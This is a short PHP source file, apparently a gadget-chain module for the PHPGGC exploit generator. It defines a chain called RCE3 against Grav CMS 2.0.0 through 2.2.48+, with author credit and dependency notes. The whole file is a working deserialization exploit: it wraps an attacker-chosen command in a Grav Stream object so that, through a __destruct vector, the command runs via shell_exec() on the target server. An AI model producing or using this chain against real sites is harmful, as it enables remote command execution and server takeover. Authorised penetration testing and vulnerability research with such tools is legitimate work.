<?php

namespace GadgetChain\Grav;

class RCE3 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '2.0.0 <= 2.2.48+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Needs symfony/console >= 6.4.27, >= 7.3.5 or >= 8.0.0, which Grav 2 installs.
    The command runs through shell_exec() and its output is not returned.';

    public function generate(array $parameters)
    {
        return new \Grav\Framework\Psr7\Stream($parameters['command']);
    }
}
